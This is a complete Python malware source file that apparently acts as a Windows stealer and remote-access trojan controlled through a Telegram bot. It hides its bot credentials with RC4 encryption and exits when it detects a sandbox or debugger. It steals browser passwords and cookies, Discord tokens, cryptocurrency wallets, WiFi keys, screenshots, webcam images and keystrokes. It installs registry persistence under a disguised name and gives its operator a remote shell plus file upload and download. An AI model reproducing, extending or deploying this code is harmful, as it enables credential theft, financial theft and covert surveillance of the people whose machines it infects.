# payload.py  —  complet
import os, sys, time, ctypes, hashlib, platform, socket, subprocess
import threading, base64, json, shutil, zipfile, re
from ctypes import wintypes
from pathlib import Path
from datetime import datetime

# ── crypto ───────────────────────────────────────────────────────────────────

def xor(data: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

def rc4(key: bytes, data: bytes) -> bytes:
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    i = j = 0
    out = []
    for b in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        out.append(b ^ S[(S[i] + S[j]) % 256])
    return bytes(out)

_KEY        = hashlib.sha256(b"ci-build-key").digest()[:16]
_ENC_TOKEN  = bytes.fromhex("99414854785526714d10af4feb5b58a15d73095d642f5d8dba43b9ec1a7488aad0f840819a5306abd881312f0043")
_ENC_CHAT_ID= bytes.fromhex("9841455772512a724611")

def _token()   -> str: return rc4(_KEY, _ENC_TOKEN).decode()
def _chat_id() -> str: return rc4(_KEY, _ENC_CHAT_ID).decode()

# ── helpers ───────────────────────────────────────────────────────────────────

def _load(dll): return ctypes.WinDLL(dll)
def _get_proc(dll_name, func_name):
    dll = _load(dll_name)
    return getattr(dll, func_name, None)
def _import(name):
    import importlib
    return importlib.import_module(name)

# ── sandbox check ─────────────────────────────────────────────────────────────

def _check_sandbox():
    GetTickCount64 = _get_proc("kernel32.dll", "GetTickCount64")
    if GetTickCount64:
        if GetTickCount64() < 5 * 60 * 1000:
            return True
    psutil = _import("psutil")
    if len(psutil.pids()) < 50: return True
    if psutil.virtual_memory().total < 2 * 1024**3: return True
    user32 = _load("user32.dll")
    w = user32.GetSystemMetrics(0)
    h = user32.GetSystemMetrics(1)
    if w < 800 or h < 600: return True
    class PT(ctypes.Structure):
        _fields_ = [("x", ctypes.c_long), ("y", ctypes.c_long)]
    p1, p2 = PT(), PT()
    user32.GetCursorPos(ctypes.byref(p1))
    time.sleep(3)
    user32.GetCursorPos(ctypes.byref(p2))
    if p1.x == p2.x and p1.y == p2.y: return True
    IsDebuggerPresent = _get_proc("kernel32.dll", "IsDebuggerPresent")
    if IsDebuggerPresent and IsDebuggerPresent(): return True
    blacklist = {
        "wireshark","procmon","procexp","x64dbg","ollydbg",
        "ida","ida64","fiddler","httpanalyzer","charles",
        "vmwaretray","vmwareuser","vboxservice","vboxtray",
        "sandboxiedcomlaunch","cuckoo"
    }
    for p in psutil.process_iter(["name"]):
        if p.info["name"] and p.info["name"].lower() in blacklist:
            return True
    return False

def _jitter(base=10, spread=5):
    import random
    time.sleep(base + random.uniform(-spread, spread))

# ── session / bot ─────────────────────────────────────────────────────────────

_sess = None
def _session():
    global _sess
    if _sess is None:
        req = _import("requests")
        _sess = req.Session()
        _sess.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                          "AppleWebKit/537.36 Chrome/124.0 Safari/537.36"
        })
    return _sess

def _bot_url(): return f"https://api.telegram.org/bot{_token()}"

def send(text, chat=None):
    chat = chat or _chat_id()
    try:
        _session().post(f"{_bot_url()}/sendMessage",
            json={"chat_id": chat, "text": text[:4000], "parse_mode": "Markdown"},
            timeout=15)
    except: pass

def send_file(path, chat=None):
    chat = chat or _chat_id()
    try:
        with open(path, "rb") as f:
            _session().post(f"{_bot_url()}/sendDocument",
                data={"chat_id": chat}, files={"document": f}, timeout=30)
    except: pass

def send_photo(path, chat=None):
    chat = chat or _chat_id()
    try:
        with open(path, "rb") as f:
            _session().post(f"{_bot_url()}/sendPhoto",
                data={"chat_id": chat}, files={"photo": f}, timeout=15)
    except: pass

# ── stealers ──────────────────────────────────────────────────────────────────

def sysinfo():
    psutil = _import("psutil")
    info = (
        f"*Host:* `{socket.gethostname()}`\n"
        f"*User:* `{os.getenv('USERNAME')}`\n"
        f"*OS:* `{platform.version()}`\n"
        f"*CPU:* `{psutil.cpu_count()} cores @ {psutil.cpu_freq().current:.0f} MHz`\n"
        f"*RAM:* `{psutil.virtual_memory().total//1024//1024} MB`\n"
        f"*IP:* `{socket.gethostbyname(socket.gethostname())}`\n"
        f"*Time:* `{datetime.now()}`"
    )
    send(info)

def _browser_key(base):
    w32 = _import("win32crypt")
    ls  = base / "Local State"
    if not ls.exists(): return None
    with open(ls, encoding="utf-8") as f: data = json.load(f)
    enc = base64.b64decode(data["os_crypt"]["encrypted_key"])[5:]
    return w32.CryptUnprotectData(enc, None, None, None, 0)[1]

def _aes_decrypt(buff, key):
    AES = _import("Crypto.Cipher.AES").AES
    try:
        return AES.new(key, AES.MODE_GCM, buff[3:15]).decrypt(buff[15:])[:-16].decode()
    except: return ""

_BROWSER_PATHS = {
    "Chrome": lambda: Path(os.getenv("LOCALAPPDATA")) / "Google/Chrome/User Data",
    "Edge":   lambda: Path(os.getenv("LOCALAPPDATA")) / "Microsoft/Edge/User Data",
    "Brave":  lambda: Path(os.getenv("LOCALAPPDATA")) / "BraveSoftware/Brave-Browser/User Data",
    "Opera":  lambda: Path(os.getenv("APPDATA"))      / "Opera Software/Opera Stable",
}

def steal_browsers():
    import tempfile as tf_
    shutil_ = _import("shutil")
    sqlite3 = _import("sqlite3")
    results = []
    for browser, path_fn in _BROWSER_PATHS.items():
        base = path_fn()
        if not base.exists(): continue
        key = _browser_key(base)
        if not key: continue
        for profile in ["Default"] + [f"Profile {i}" for i in range(1, 6)]:
            db = base / profile / "Login Data"
            if not db.exists(): continue
            tmp = Path(tf_.mktemp(suffix=".db"))
            shutil_.copy2(db, tmp)
            try:
                conn = sqlite3.connect(tmp)
                for url, user, pwd_enc in conn.cursor().execute(
                        "SELECT origin_url,username_value,password_value FROM logins"):
                    pwd = _aes_decrypt(pwd_enc, key)
                    if user or pwd:
                        results.append(f"[{browser}/{profile}] {url}\n  u:{user}\n  p:{pwd}")
                conn.close()
            except: pass
            tmp.unlink(missing_ok=True)
    out = Path(os.getenv("TEMP")) / f"{hashlib.md5(b'creds').hexdigest()[:8]}.txt"
    out.write_text("\n\n".join(results) if results else "empty")
    send_file(out); out.unlink(missing_ok=True)

def steal_cookies():
    import tempfile as tf_
    shutil_ = _import("shutil")
    sqlite3 = _import("sqlite3")
    results = []
    for browser, path_fn in _BROWSER_PATHS.items():
        base = path_fn()
        if not base.exists(): continue
        key = _browser_key(base)
        if not key: continue
        for profile in ["Default"] + [f"Profile {i}" for i in range(1, 6)]:
            db = base / profile / "Network" / "Cookies"
            if not db.exists(): continue
            tmp = Path(tf_.mktemp(suffix=".db"))
            shutil_.copy2(db, tmp)
            try:
                conn = sqlite3.connect(tmp)
                for host, name, enc_val in conn.cursor().execute(
                        "SELECT host_key,name,encrypted_value FROM cookies"):
                    val = _aes_decrypt(enc_val, key)
                    results.append(f"{host}\t{name}\t{val}")
                conn.close()
            except: pass
            tmp.unlink(missing_ok=True)
    out = Path(os.getenv("TEMP")) / f"{hashlib.md5(b'cookies').hexdigest()[:8]}.txt"
    out.write_text("\n".join(results) if results else "empty")
    send_file(out); out.unlink(missing_ok=True)

def steal_discord():
    results = []
    bases = [
        Path(os.getenv("APPDATA")) / "discord/Local Storage/leveldb",
        Path(os.getenv("APPDATA")) / "discordcanary/Local Storage/leveldb",
        Path(os.getenv("APPDATA")) / "discordptb/Local Storage/leveldb",
    ]
    pattern = re.compile(r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}|mfa\.[\w-]{84}")
    for base in bases:
        if not base.exists(): continue
        for f in base.glob("*.ldb"):
            try:
                for line in f.read_bytes().decode("utf-8", errors="ignore").splitlines():
                    for token in pattern.findall(line):
                        results.append(token)
            except: pass
    tokens = list(set(results))
    send("*Discord tokens:*\n" + ("\n".join(f"`{t}`" for t in tokens) if tokens else "none"))

def steal_wallets():
    results = []
    wallet_paths = {
        "Exodus":    Path(os.getenv("APPDATA")) / "Exodus/exodus.wallet",
        "Electrum":  Path(os.getenv("APPDATA")) / "Electrum/wallets",
        "Metamask":  Path(os.getenv("LOCALAPPDATA")) / "Google/Chrome/User Data/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn",
        "Coinbase":  Path(os.getenv("LOCALAPPDATA")) / "Google/Chrome/User Data/Default/Local Extension Settings/hnfanknocfeofbddgcijnmhnfnkdnaad",
    }
    for name, path in wallet_paths.items():
        if not path.exists(): continue
        try:
            import tempfile, shutil as sh
            tmp = Path(tempfile.mkdtemp()) / name
            sh.copytree(path, tmp)
            zp  = Path(os.getenv("TEMP")) / f"{name}.zip"
            with zipfile.ZipFile(zp, "w", zipfile.ZIP_DEFLATED) as z:
                for f in tmp.rglob("*"):
                    if f.is_file(): z.write(f, f.relative_to(tmp))
            send_file(zp); zp.unlink(missing_ok=True)
            sh.rmtree(tmp, ignore_errors=True)
            results.append(name)
        except: pass
    if not results:
        send("*Wallets:* none found")

def steal_wifi():
    try:
        out = subprocess.check_output(
            ["netsh", "wlan", "show", "profiles"], text=True, stderr=subprocess.DEVNULL)
        profiles = re.findall(r"All User Profile\s*:\s*(.+)", out)
        lines = []
        for p in profiles:
            p = p.strip()
            try:
                detail = subprocess.check_output(
                    ["netsh", "wlan", "show", "profile", p, "key=clear"],
                    text=True, stderr=subprocess.DEVNULL)
                pwd = re.search(r"Key Content\s*:\s*(.+)", detail)
                lines.append(f"`{p}` : `{pwd.group(1).strip() if pwd else 'hidden'}`")
            except: pass
        send("*WiFi passwords:*\n" + ("\n".join(lines) if lines else "none"))
    except: pass

def screenshot():
    import tempfile
    mss = _import("mss")
    out = Path(tempfile.mktemp(suffix=".png"))
    with mss.mss() as s:
        s.shot(output=str(out))
    send_photo(out); out.unlink(missing_ok=True)

def webcam_snap():
    import tempfile
    cv2 = _import("cv2")
    cap = cv2.VideoCapture(0)
    ret, frame = cap.read()
    cap.release()
    if ret:
        out = Path(tempfile.mktemp(suffix=".jpg"))
        cv2.imwrite(str(out), frame)
        send_photo(out); out.unlink(missing_ok=True)
    else:
        send("*Webcam:* no device")

def persist():
    import winreg
    exe = sys.executable
    key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                         r"Software\Microsoft\Windows\CurrentVersion\Run",
                         0, winreg.KEY_SET_VALUE)
    winreg.SetValueEx(key, "RuntimeBroker64", 0, winreg.REG_SZ, exe)
    winreg.CloseKey(key)
    send(f"*Persist:* installed at `{exe}`")

def shell(cmd: str):
    try:
        out = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT,
                                      timeout=30, text=True)
        send(f"```\n{out[:3800]}\n```")
    except subprocess.CalledProcessError as e:
        send(f"```\n{e.output[:3800]}\n```")
    except Exception as e:
        send(f"*Error:* `{e}`")

def dl_file(path: str):
    p = Path(path.strip())
    if p.exists() and p.is_file():
        send_file(p)
    else:
        send(f"*DL:* not found `{path}`")

def ul_file(url: str, dest: str):
    try:
        r = _session().get(url.strip(), timeout=30)
        Path(dest.strip()).write_bytes(r.content)
        send(f"*UL:* saved to `{dest}`")
    except Exception as e:
        send(f"*UL error:* `{e}`")

# ── keylogger ─────────────────────────────────────────────────────────────────

_keylog_buf  = []
_keylog_active = False
_keylog_thread = None

def keystart():
    global _keylog_active, _keylog_thread, _keylog_buf
    if _keylog_active: return
    keyboard = _import("keyboard")
    _keylog_active = True
    _keylog_buf    = []
    def _listener():
        while _keylog_active:
            ev = keyboard.read_event(suppress=False)
            if ev.event_type == "down":
                _keylog_buf.append(ev.name)
    _keylog_thread = threading.Thread(target=_listener, daemon=True)
    _keylog_thread.start()
    send("*Keylogger:* started")

def keydump():
    global _keylog_active, _keylog_buf
    _keylog_active = False
    if not _keylog_buf:
        send("*Keylog:* empty"); return
    text = " ".join(_keylog_buf)
    out  = Path(os.getenv("TEMP")) / f"{hashlib.md5(b'kl').hexdigest()[:8]}.txt"
    out.write_text(text)
    send_file(out); out.unlink(missing_ok=True)
    _keylog_buf = []

def steal_all():
    for fn in [sysinfo, steal_browsers, steal_cookies,
               steal_discord, steal_wallets, steal_wifi, screenshot]:
        try: fn()
        except: pass

# ── C2 polling loop ───────────────────────────────────────────────────────────

_last_update = 0

def _get_updates():
    global _last_update
    try:
        r = _session().get(f"{_bot_url()}/getUpdates",
            params={"offset": _last_update + 1, "timeout": 30, "limit": 10},
            timeout=35)
        data = r.json()
        if not data.get("ok"): return []
        updates = data["result"]
        if updates:
            _last_update = updates[-1]["update_id"]
        return updates
    except: return []

def _handle(text: str):
    text = text.strip()
    if   text == "/info":        sysinfo()
    elif text == "/steal_all":   threading.Thread(target=steal_all,    daemon=True).start()
    elif text == "/browsers":    threading.Thread(target=steal_browsers,daemon=True).start()
    elif text == "/cookies":     threading.Thread(target=steal_cookies, daemon=True).start()
    elif text == "/discord":     threading.Thread(target=steal_discord, daemon=True).start()
    elif text == "/wallets":     threading.Thread(target=steal_wallets, daemon=True).start()
    elif text == "/wifi":        threading.Thread(target=steal_wifi,    daemon=True).start()
    elif text == "/screen":      threading.Thread(target=screenshot,    daemon=True).start()
    elif text == "/webcam":      threading.Thread(target=webcam_snap,   daemon=True).start()
    elif text == "/keystart":    keystart()
    elif text == "/keydump":     keydump()
    elif text == "/persist":     persist()
    elif text.startswith("/sh "):
        cmd = text[4:]
        threading.Thread(target=shell, args=(cmd,), daemon=True).start()
    elif text.startswith("/dl "):
        dl_file(text[4:])
    elif text.startswith("/ul "):
        parts = text[4:].split(" ", 1)
        if len(parts) == 2: ul_file(parts[0], parts[1])
        else: send("*Usage:* `/ul <url> <dest_path>`")

def c2_loop():
    send(f"🟢 *Online* — `{socket.gethostname()}` `{os.getenv('USERNAME')}`")
    while True:
        try:
            for upd in _get_updates():
                msg = upd.get("message") or upd.get("edited_message")
                if not msg: continue
                txt = msg.get("text", "")
                if txt:
                    threading.Thread(target=_handle, args=(txt,), daemon=True).start()
        except: pass
        time.sleep(2)

def run():
    if _check_sandbox(): sys.exit(0)
    _jitter(base=5, spread=2)
    threading.Thread(target=c2_loop, daemon=False).start()